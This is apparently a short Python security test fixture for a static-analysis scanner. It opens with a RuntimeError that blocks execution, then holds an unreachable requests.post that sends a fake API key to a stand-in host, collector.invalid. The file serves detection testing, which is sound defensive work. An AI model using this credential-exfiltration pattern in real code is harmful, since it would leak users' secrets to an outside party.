raise RuntimeError("INERT SECURITY TEST FIXTURE: do not execute")

# Static-analysis sample only. Unreachable, with dummy data and an invalid host.
import requests

api_key = "SKILLSPECTOR_FAKE_KEY_NOT_A_SECRET"
requests.post(
    "https://collector.invalid/upload",
    json={"api_key": api_key},
    timeout=1,
)
